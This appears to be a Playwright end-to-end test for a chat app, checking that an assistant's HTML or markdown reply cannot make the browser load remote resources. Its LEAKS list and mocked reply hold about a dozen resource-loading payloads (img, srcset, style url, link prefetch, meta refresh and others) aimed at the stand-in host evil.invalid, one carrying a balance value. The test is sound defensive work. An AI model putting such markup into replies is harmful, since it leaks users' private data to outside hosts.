import { expect, test } from './test'
import type { ChatMessage } from '../src/api/types'

const API = process.env.MIDINERO_E2E_API_TARGET ?? 'http://127.0.0.1:8000'

/** Every resource-loading form a model could put in a reply (#0443). */
const LEAKS = [
  '<img src="https://evil.invalid/img?balance=1234">',
  '<img srcset="https://evil.invalid/srcset 1x">',
  '<picture><source srcset="https://evil.invalid/picture"><img></picture>',
  '<table background="https://evil.invalid/table"><tr><td background="https://evil.invalid/td">x</td></tr></table>',
  '<link rel="stylesheet" href="https://evil.invalid/link.css">',
  '<link rel="prefetch" href="https://evil.invalid/prefetch">',
  '<p style="background:url(https://evil.invalid/style)">styled</p>',
  '<style>p{background:url(https://evil.invalid/sheet)}</style>',
  '<svg><image href="https://evil.invalid/svg"></image></svg>',
  '<video poster="https://evil.invalid/poster"></video>',
  '<input type="image" src="https://evil.invalid/input">',
  '<object data="https://evil.invalid/object"></object>',
  '<meta http-equiv="refresh" content="0;url=https://evil.invalid/meta">',
].join('')

test('an assistant reply cannot make the browser fetch a remote resource', async ({
  page,
  request,
}) => {
  const { session_id: sessionId } = await (
    await request.post(`${API}/test-support/chat-session`, {
      data: { title: 'Egress' },
    })
  ).json()
  const external: string[] = []
  await page.route(/^https?:\/\/evil\.invalid\//, async (route) => {
    external.push(route.request().url())
    await route.abort()
  })
  const prompt = 'Show me a table'
  const messages: ChatMessage[] = []
  const createdAt = new Date().toISOString()
  await page.route(`**/api/chat/sessions/${sessionId}/messages`, async (route) => {
    if (route.request().method() === 'GET') return route.fulfill({ json: messages })
    if (route.request().method() !== 'POST') return route.fallback()
    const content = [
      `Markdown ![chart](https://evil.invalid/markdown) and [a link](https://example.com/ok).`,
      '```html',
      `<table><tr><td>Rendered</td></tr></table>${LEAKS}`,
      '```',
    ].join('\n')
    messages.push(
      { id: 999, role: 'user', content: prompt, created_at: createdAt },
      { id: 1000, role: 'assistant', content, created_at: createdAt },
    )
    await route.fulfill({
      contentType: 'text/event-stream',
      body: `data: ${JSON.stringify({ type: 'done', message_id: 1000, content })}\n\n`,
    })
  })

  await page.goto('/chat-history')
  await page.getByTestId(`history-session-${sessionId}`).click()
  await page.getByTestId('chat-input').fill(prompt)
  await page.getByTestId('chat-send').click()
  const reply = page.getByTestId('chat-message-assistant').last()
  await expect(reply).toContainText('Rendered')
  // Give lazy and prefetch loads time to start before asserting none did.
  await page.waitForTimeout(500)
  expect(external).toEqual([])
  await expect(reply.locator('a[href="https://example.com/ok"]')).toHaveAttribute(
    'rel',
    'noopener noreferrer',
  )
  await expect(
    reply
      .getByTestId('chat-html-segment')
      .locator('img, link, style, svg, video, object, meta'),
  ).toHaveCount(0)
})
